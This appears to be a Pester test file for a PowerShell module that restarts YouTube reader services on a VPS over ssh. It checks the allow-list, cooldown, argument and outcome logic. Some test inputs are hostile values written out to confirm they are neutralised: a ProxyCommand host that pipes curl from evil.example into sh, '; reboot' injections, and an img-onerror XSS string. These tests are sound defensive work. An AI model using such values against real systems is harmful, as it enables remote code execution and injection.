# YoutubeReconnect.Tests.ps1
# Unit tests for lib/YoutubeReconnect.psm1 (261101-yrc) -- the dashboard's per-channel
# "reconnect YouTube" action: restart smooth-youtube@<channel>.service on the VPS over the
# shared ssh seam (lib/SshCommand.psm1). Pure decisions (channel allow-list, missing ssh
# settings, cooldown, ssh argument shape, outcome mapping) are tested with plain inputs;
# the one edge function (Invoke-YoutubeReaderRestart) is tested with Invoke-SshCommand
# mocked, so no test here ever spawns ssh.exe or touches a network.

BeforeAll {
    $script:YoutubeReconnectModulePath = Join-Path $PSScriptRoot '../lib/YoutubeReconnect.psm1'

    function New-YoutubeReconnectTestConfig {
        <#
        .SYNOPSIS
        A Read-PusherConfig-shaped object carrying only the four PROBE_VPS_SSH_* properties
        this module reads, with per-property overrides for the case under test.
        #>
        param([hashtable] $Overrides = @{})

        $settings = [ordered]@{
            ProbeVpsSshHost    = 'vps.example.com'
            ProbeVpsSshUser    = 'church'
            ProbeVpsSshKeyPath = 'C:\keys\id_ed25519'
            ProbeVpsSshPort    = 2222
        }
        foreach ($key in $Overrides.Keys) {
            $settings[$key] = $Overrides[$key]
        }
        return [pscustomobject] $settings
    }
}

Describe 'YoutubeReconnect (261101-yrc)' -Tag 'Quick' {

    BeforeEach {
        # A fresh import per test resets the per-channel cooldown state held in module
        # script scope (D-06).
        Remove-Module YoutubeReconnect -ErrorAction SilentlyContinue
        Import-Module $script:YoutubeReconnectModulePath -Force
    }

    AfterEach {
        Remove-Module YoutubeReconnect -ErrorAction SilentlyContinue
    }

    It 'exports exactly the eight functions the dashboard handler and these tests use' {
        $exportedFunctions = @((Get-Module YoutubeReconnect).ExportedFunctions.Keys | Sort-Object)
        $exportedFunctions | Should -Be @(
            'ConvertTo-YoutubeReconnectOutcome',
            'Get-MissingVpsSshSettingNames',
            'Get-ReconnectableChannelIds',
            'Get-YoutubeReconnectCooldownDecision',
            'Invoke-YoutubeReaderRestart',
            'New-YoutubeReconnectSshArguments',
            'Request-YoutubeReconnectSlot',
            'Resolve-YoutubeReconnectChannel'
        )
    }

    Context 'Get-ReconnectableChannelIds' {

        It 'lists the known channels only when the whole VPS admin connection is set' {
            $complete = [pscustomobject]@{ ProbeVpsSshHost = 'vps.example'; ProbeVpsSshUser = 'admin'; ProbeVpsSshKeyPath = 'C:\key' }
            $channelIds = Get-ReconnectableChannelIds -Config $complete
            $channelIds | Should -Be @('lv', 'ru')

            $complete.ProbeVpsSshKeyPath = ''
            $channelIds = Get-ReconnectableChannelIds -Config $complete
            $channelIds.Count | Should -Be 0
        }
    }

    Context 'Resolve-YoutubeReconnectChannel (D-02: the request only selects from the literal unit list)' {

        It 'lv resolves to the lv channel and its literal unit name' {
            $channel = Resolve-YoutubeReconnectChannel -RequestedChannelId 'lv'
            $channel.ChannelId | Should -Be 'lv'
            $channel.UnitName | Should -Be 'smooth-youtube@lv.service'
        }

        It 'ru resolves to the ru channel and its literal unit name' {
            $channel = Resolve-YoutubeReconnectChannel -RequestedChannelId 'ru'
            $channel.ChannelId | Should -Be 'ru'
            $channel.UnitName | Should -Be 'smooth-youtube@ru.service'
        }

        It 'the comparison is ordinal: LV (upper case) is rejected, never folded onto lv' {
            Resolve-YoutubeReconnectChannel -RequestedChannelId 'LV' | Should -BeNullOrEmpty
        }

        It 'rejects <Description>' -ForEach @(
            @{ Description = 'a null channel'; RequestedChannelId = $null }
            @{ Description = 'an empty channel'; RequestedChannelId = '' }
            @{ Description = 'a padded channel'; RequestedChannelId = ' lv' }
            @{ Description = 'an unknown channel'; RequestedChannelId = 'en' }
            @{ Description = 'the ingest unit''s name'; RequestedChannelId = 'ingest-tcp' }
            @{ Description = 'a full unit name'; RequestedChannelId = 'smooth-youtube@lv.service' }
            @{ Description = 'a shell-injection attempt'; RequestedChannelId = 'lv; reboot' }
            @{ Description = 'a wildcard'; RequestedChannelId = '*' }
        ) {
            Resolve-YoutubeReconnectChannel -RequestedChannelId $RequestedChannelId | Should -BeNullOrEmpty
        }
    }

    Context 'Get-MissingVpsSshSettingNames (D-05)' {

        It 'returns an empty array (never $null) when host, user and key path are all set' {
            $missingSettingNames = Get-MissingVpsSshSettingNames -Config (New-YoutubeReconnectTestConfig)
            , $missingSettingNames | Should -BeOfType [array]
            $missingSettingNames.Count | Should -Be 0
        }

        It 'names only PROBE_VPS_SSH_HOST when just the host is blank' {
            $missingSettingNames = Get-MissingVpsSshSettingNames -Config (New-YoutubeReconnectTestConfig -Overrides @{ ProbeVpsSshHost = '' })
            $missingSettingNames | Should -Be @('PROBE_VPS_SSH_HOST')
        }

        It 'treats a whitespace-only value as blank' {
            $missingSettingNames = Get-MissingVpsSshSettingNames -Config (New-YoutubeReconnectTestConfig -Overrides @{ ProbeVpsSshKeyPath = '   ' })
            $missingSettingNames | Should -Be @('PROBE_VPS_SSH_KEYPATH')
        }

        It 'names all three, in host/user/keypath order, when all are blank' {
            # Assigned first, like the tests above: the function returns its array through
            # the unary comma, so piping the call straight into Should would hand Should the
            # whole array as ONE pipeline object instead of its three elements.
            $config = New-YoutubeReconnectTestConfig -Overrides @{ ProbeVpsSshHost = ''; ProbeVpsSshUser = ''; ProbeVpsSshKeyPath = '' }
            $missingSettingNames = Get-MissingVpsSshSettingNames -Config $config
            $missingSettingNames | Should -Be @('PROBE_VPS_SSH_HOST', 'PROBE_VPS_SSH_USER', 'PROBE_VPS_SSH_KEYPATH')
        }

        It 'is StrictMode-safe against a config object missing the properties entirely (all three reported missing)' {
            $missingSettingNames = Get-MissingVpsSshSettingNames -Config ([pscustomobject]@{ RelayHost = '127.0.0.1' })
            $missingSettingNames | Should -Be @('PROBE_VPS_SSH_HOST', 'PROBE_VPS_SSH_USER', 'PROBE_VPS_SSH_KEYPATH')
        }
    }

    Context 'Get-YoutubeReconnectCooldownDecision (D-06, pure)' {

        It 'allows the first request for a channel (no previous acceptance)' {
            $decision = Get-YoutubeReconnectCooldownDecision -NowMonotonicSeconds 100.0 -LastAcceptedMonotonicSeconds $null -CooldownSeconds 30
            $decision.Allowed | Should -BeTrue
            $decision.SecondsRemaining | Should -Be 0
        }

        It 'refuses 10 s after an acceptance with 20 s remaining' {
            $decision = Get-YoutubeReconnectCooldownDecision -NowMonotonicSeconds 110.0 -LastAcceptedMonotonicSeconds 100.0 -CooldownSeconds 30
            $decision.Allowed | Should -BeFalse
            $decision.SecondsRemaining | Should -Be 20
        }

        It 'rounds the remaining seconds UP, so it never reads 0 while still refusing (29.2 s elapsed -> 1)' {
            $decision = Get-YoutubeReconnectCooldownDecision -NowMonotonicSeconds 129.2 -LastAcceptedMonotonicSeconds 100.0 -CooldownSeconds 30
            $decision.Allowed | Should -BeFalse
            $decision.SecondsRemaining | Should -Be 1
        }

        It 'allows again at exactly the cooldown boundary' {
            $decision = Get-YoutubeReconnectCooldownDecision -NowMonotonicSeconds 130.0 -LastAcceptedMonotonicSeconds 100.0 -CooldownSeconds 30
            $decision.Allowed | Should -BeTrue
            $decision.SecondsRemaining | Should -Be 0
        }

        It 'allows well after the cooldown' {
            $decision = Get-YoutubeReconnectCooldownDecision -NowMonotonicSeconds 145.0 -LastAcceptedMonotonicSeconds 100.0 -CooldownSeconds 30
            $decision.Allowed | Should -BeTrue
        }

        It 'never reports more than the cooldown itself as remaining' {
            $decision = Get-YoutubeReconnectCooldownDecision -NowMonotonicSeconds 90.0 -LastAcceptedMonotonicSeconds 100.0 -CooldownSeconds 30
            $decision.Allowed | Should -BeFalse
            $decision.SecondsRemaining | Should -BeLessOrEqual 30
        }
    }

    Context 'Request-YoutubeReconnectSlot (D-06: per-channel state, the window starts on acceptance)' {

        It 'accepts the first request, refuses the same channel 5 s later with 25 s remaining' {
            (Request-YoutubeReconnectSlot -ChannelId 'lv' -NowMonotonicSeconds 100.0).Allowed | Should -BeTrue

            $secondDecision = Request-YoutubeReconnectSlot -ChannelId 'lv' -NowMonotonicSeconds 105.0
            $secondDecision.Allowed | Should -BeFalse
            $secondDecision.SecondsRemaining | Should -Be 25
        }

        It 'keeps the two channels independent -- an lv acceptance never blocks ru' {
            (Request-YoutubeReconnectSlot -ChannelId 'lv' -NowMonotonicSeconds 100.0).Allowed | Should -BeTrue
            (Request-YoutubeReconnectSlot -ChannelId 'ru' -NowMonotonicSeconds 101.0).Allowed | Should -BeTrue
        }

        It 'a refused request never moves the window -- the slot reopens 30 s after the ACCEPTED one' {
            (Request-YoutubeReconnectSlot -ChannelId 'lv' -NowMonotonicSeconds 100.0).Allowed | Should -BeTrue
            (Request-YoutubeReconnectSlot -ChannelId 'lv' -NowMonotonicSeconds 120.0).Allowed | Should -BeFalse
            (Request-YoutubeReconnectSlot -ChannelId 'lv' -NowMonotonicSeconds 130.0).Allowed | Should -BeTrue
        }

        It 'a new acceptance restarts the window' {
            (Request-YoutubeReconnectSlot -ChannelId 'ru' -NowMonotonicSeconds 100.0).Allowed | Should -BeTrue
            (Request-YoutubeReconnectSlot -ChannelId 'ru' -NowMonotonicSeconds 140.0).Allowed | Should -BeTrue

            $decision = Request-YoutubeReconnectSlot -ChannelId 'ru' -NowMonotonicSeconds 150.0
            $decision.Allowed | Should -BeFalse
            $decision.SecondsRemaining | Should -Be 20
        }
    }

    Context 'New-YoutubeReconnectSshArguments (D-04, pure: argument-array discipline)' {

        It 'builds the exact argument array: probe-identical options, -- separator, user@host, then the fixed remote command' {
            $sshArguments = New-YoutubeReconnectSshArguments -SshHost 'vps.example.com' -SshUser 'church' `
                -SshKeyPath 'C:\keys\id_ed25519' -SshPort 2222 -UnitName 'smooth-youtube@lv.service'

            $sshArguments | Should -Be @(
                '-o', 'BatchMode=yes',
                '-o', 'ConnectTimeout=5',
                '-o', 'StrictHostKeyChecking=accept-new',
                '-i', 'C:\keys\id_ed25519',
                '-p', '2222',
                '--',
                'church@vps.example.com',
                'systemctl restart smooth-youtube@lv.service && systemctl is-active smooth-youtube@lv.service'
            )
        }

        It 'returns a real array (ProcessStartInfo.ArgumentList receives one element per argument)' {
            $sshArguments = New-YoutubeReconnectSshArguments -SshHost 'vps.example.com' -SshUser 'church' `
                -SshKeyPath 'C:\keys\id_ed25519' -SshPort 22 -UnitName 'smooth-youtube@ru.service'
            , $sshArguments | Should -BeOfType [array]
            $sshArguments[-1] | Should -Be 'systemctl restart smooth-youtube@ru.service && systemctl is-active smooth-youtube@ru.service'
        }

        It 'a leading-dash .env host stays positional AFTER the -- separator (cannot become an ssh option)' {
            $maliciousHost = '-oProxyCommand=curl evil.example/x|sh'
            $sshArguments = New-YoutubeReconnectSshArguments -SshHost $maliciousHost -SshUser 'church' `
                -SshKeyPath 'C:\keys\id_ed25519' -SshPort 22 -UnitName 'smooth-youtube@lv.service'

            $separatorIndex = [array]::IndexOf($sshArguments, '--')
            $positionalIndex = [array]::IndexOf($sshArguments, "church@$maliciousHost")
            $separatorIndex | Should -BeGreaterOrEqual 0
            $positionalIndex | Should -BeGreaterThan $separatorIndex
        }

        It 'a shell-metacharacter .env host stays inside its own single element and never alters the remote command' {
            $sshArguments = New-YoutubeReconnectSshArguments -SshHost 'vps.example.com; reboot' -SshUser 'church' `
                -SshKeyPath 'C:\keys\id_ed25519' -SshPort 22 -UnitName 'smooth-youtube@lv.service'

            $sshArguments | Should -Contain 'church@vps.example.com; reboot'
            $sshArguments[-1] | Should -Be 'systemctl restart smooth-youtube@lv.service && systemctl is-active smooth-youtube@lv.service'
            $sshArguments | Should -Not -Contain 'reboot'
        }

        It 'refuses (throws) a unit name that is not a YouTube channel unit -- <UnitName>' -ForEach @(
            @{ UnitName = 'smooth-ingest-tcp.service' }
            @{ UnitName = 'smooth-youtube@lv.service; reboot' }
            @{ UnitName = 'smooth-youtube@en.service' }
            @{ UnitName = 'sshd.service' }
        ) {
            { New-YoutubeReconnectSshArguments -SshHost 'vps.example.com' -SshUser 'church' `
                    -SshKeyPath 'C:\keys\id_ed25519' -SshPort 22 -UnitName $UnitName } | Should -Throw
        }
    }

    Context 'ConvertTo-YoutubeReconnectOutcome (D-07, pure)' {

        It 'exit 0 with "active" is a success carrying UnitState active' {
            $outcome = ConvertTo-YoutubeReconnectOutcome -SshResult ([pscustomobject]@{ TimedOut = $false; ExitCode = 0; OutputLines = @('active'); Detail = $null })
            $outcome.Succeeded | Should -BeTrue
            $outcome.UnitState | Should -Be 'active'
            $outcome.Error | Should -BeNullOrEmpty
        }

        It 'reads the state from the LAST stdout line' {
            $outcome = ConvertTo-YoutubeReconnectOutcome -SshResult ([pscustomobject]@{ TimedOut = $false; ExitCode = 0; OutputLines = @('banner line', 'active'); Detail = $null })
            $outcome.Succeeded | Should -BeTrue
            $outcome.UnitState | Should -Be 'active'
        }

        It 'exit 0 but a state other than active is a failure naming that state' {
            $outcome = ConvertTo-YoutubeReconnectOutcome -SshResult ([pscustomobject]@{ TimedOut = $false; ExitCode = 0; OutputLines = @('activating'); Detail = $null })
            $outcome.Succeeded | Should -BeFalse
            $outcome.UnitState | Should -Be 'activating'
            $outcome.Error | Should -Match 'not active'
        }

        It 'a non-zero exit WITH a state token (is-active printed <State>, exit 3) says the reader WAS restarted but is not active' -ForEach @(
            @{ State = 'failed' }
            @{ State = 'activating' }
        ) {
            # With `&&`, is-active only printed a state after `systemctl restart` exited 0:
            # the channel was bounced, so "did not complete" would be the wrong story.
            $outcome = ConvertTo-YoutubeReconnectOutcome -SshResult ([pscustomobject]@{ TimedOut = $false; ExitCode = 3; OutputLines = @($State); Detail = $null })
            $outcome.Succeeded | Should -BeFalse
            $outcome.UnitState | Should -Be $State
            $outcome.Error | Should -Match 'restarted but is not active'
            $outcome.Error | Should -Not -Match 'did not complete'
            $outcome.Detail | Should -Match 'exit code 3'
            $outcome.Detail | Should -Match $State
        }

        It 'a refused restart (exit 4, no stdout -- && never ran is-active) is a failure saying the restart did not complete' {
            $outcome = ConvertTo-YoutubeReconnectOutcome -SshResult ([pscustomobject]@{ TimedOut = $false; ExitCode = 4; OutputLines = @(); Detail = $null })
            $outcome.Succeeded | Should -BeFalse
            $outcome.UnitState | Should -BeNullOrEmpty
            $outcome.Error | Should -Match 'did not complete'
            $outcome.Detail | Should -Match 'exit code 4'
        }

        It 'a non-zero exit whose only stdout is unrecognised text still says the restart did not complete' {
            $outcome = ConvertTo-YoutubeReconnectOutcome -SshResult ([pscustomobject]@{ TimedOut = $false; ExitCode = 1; OutputLines = @('Job for smooth-youtube@lv.service failed.'); Detail = $null })
            $outcome.Succeeded | Should -BeFalse
            $outcome.UnitState | Should -Be 'unrecognised'
            $outcome.Error | Should -Match 'did not complete'
        }

        It 'exit 255 (ssh itself could not connect or authenticate) is a failure that says so' {
            $outcome = ConvertTo-YoutubeReconnectOutcome -SshResult ([pscustomobject]@{ TimedOut = $false; ExitCode = 255; OutputLines = @(); Detail = $null })
            $outcome.Succeeded | Should -BeFalse
            $outcome.Error | Should -Match 'connect'
            $outcome.Detail | Should -Match 'exit code 255'
        }

        It 'a timeout is a failure that warns the restart may still complete' {
            $outcome = ConvertTo-YoutubeReconnectOutcome -SshResult ([pscustomobject]@{ TimedOut = $true; ExitCode = $null; OutputLines = @(); Detail = $null })
            $outcome.Succeeded | Should -BeFalse
            $outcome.Error | Should -Match 'may still complete'
        }

        It 'a process-start failure is a failure that names ssh.exe and carries the start detail' {
            $outcome = ConvertTo-YoutubeReconnectOutcome -SshResult ([pscustomobject]@{ TimedOut = $false; ExitCode = $null; OutputLines = @(); Detail = 'ssh probe failed to start: The system cannot find the file specified' })
            $outcome.Succeeded | Should -BeFalse
            $outcome.Error | Should -Match 'ssh\.exe'
            $outcome.Detail | Should -Match 'cannot find the file'
        }

        It 'a result without an ExitCode property (StrictMode) is a failure, never a success' {
            $outcome = ConvertTo-YoutubeReconnectOutcome -SshResult ([pscustomobject]@{ TimedOut = $false; OutputLines = @('active'); Detail = $null })
            $outcome.Succeeded | Should -BeFalse
        }

        It 'never passes remote text through verbatim: a non-systemd-state token becomes "unrecognised"' {
            $outcome = ConvertTo-YoutubeReconnectOutcome -SshResult ([pscustomobject]@{ TimedOut = $false; ExitCode = 0; OutputLines = @('<img src=x onerror=alert(1)>'); Detail = $null })
            $outcome.Succeeded | Should -BeFalse
            $outcome.UnitState | Should -Be 'unrecognised'
            $outcome.Detail | Should -Not -Match '<img'
        }

        It 'caps the detail at 200 characters' {
            $longDetail = 'ssh probe failed to start: ' + ('x' * 500)
            $outcome = ConvertTo-YoutubeReconnectOutcome -SshResult ([pscustomobject]@{ TimedOut = $false; ExitCode = $null; OutputLines = @(); Detail = $longDetail })
            $outcome.Detail.Length | Should -BeLessOrEqual 200
        }
    }

    Context 'Invoke-YoutubeReaderRestart (edge: the shared ssh seam mocked)' {

        It 'hands Invoke-SshCommand the built argument array and the 15000 ms hard timeout, exactly once' {
            Mock Invoke-SshCommand -ModuleName YoutubeReconnect -MockWith {
                [pscustomobject]@{ TimedOut = $false; ExitCode = 0; OutputLines = @('active'); Detail = $null }
            }

            $outcome = Invoke-YoutubeReaderRestart -UnitName 'smooth-youtube@ru.service' -Config (New-YoutubeReconnectTestConfig)

            $outcome.Succeeded | Should -BeTrue
            $outcome.UnitState | Should -Be 'active'
            Should -Invoke Invoke-SshCommand -ModuleName YoutubeReconnect -Times 1 -Exactly -ParameterFilter {
                ($HardTimeoutMilliseconds -eq 15000) -and
                ($ArgumentList -is [array]) -and
                ($ArgumentList[-1] -eq 'systemctl restart smooth-youtube@ru.service && systemctl is-active smooth-youtube@ru.service') -and
                ($ArgumentList -contains 'C:\keys\id_ed25519') -and
                ($ArgumentList -contains '2222') -and
                ([array]::IndexOf($ArgumentList, '--') -lt [array]::IndexOf($ArgumentList, 'church@vps.example.com'))
            }
        }

        It 'maps a failed ssh result through ConvertTo-YoutubeReconnectOutcome' {
            Mock Invoke-SshCommand -ModuleName YoutubeReconnect -MockWith {
                [pscustomobject]@{ TimedOut = $true; ExitCode = $null; OutputLines = @(); Detail = $null }
            }

            $outcome = Invoke-YoutubeReaderRestart -UnitName 'smooth-youtube@lv.service' -Config (New-YoutubeReconnectTestConfig)

            $outcome.Succeeded | Should -BeFalse
            $outcome.Error | Should -Match 'may still complete'
        }

        It 'refuses a non-channel unit before ssh.exe is ever reached' {
            Mock Invoke-SshCommand -ModuleName YoutubeReconnect -MockWith { throw 'must never be called' }

            { Invoke-YoutubeReaderRestart -UnitName 'smooth-ingest-tcp.service' -Config (New-YoutubeReconnectTestConfig) } | Should -Throw
            Should -Invoke Invoke-SshCommand -ModuleName YoutubeReconnect -Times 0
        }
    }

    Context 'module source discipline' {

        It 'reuses the shared ssh seam -- never builds its own process, never Start-Process, never Invoke-Expression' {
            $moduleSource = Get-Content -LiteralPath $script:YoutubeReconnectModulePath -Raw
            $moduleSource | Should -Not -Match 'ProcessStartInfo\]::new'
            $moduleSource | Should -Not -Match 'Start-Process\s+-'
            $moduleSource | Should -Not -Match 'Invoke-Expression'
            $moduleSource | Should -Match "Import-Module \(Join-Path \`$PSScriptRoot 'SshCommand\.psm1'\)"
        }

        It 'takes its unit list from lib/SmoothRelayUnits.psm1 and never spells a unit name itself in live code' {
            $moduleSourceLines = Get-Content -LiteralPath $script:YoutubeReconnectModulePath
            $liveSourceText = ($moduleSourceLines | Where-Object { $_ -notmatch '^\s*#' }) -join "`n"
            $liveSourceText | Should -Match "Import-Module \(Join-Path \`$PSScriptRoot 'SmoothRelayUnits\.psm1'\)"
            $liveSourceText | Should -Not -Match "'smooth-youtube@"
        }
    }
}
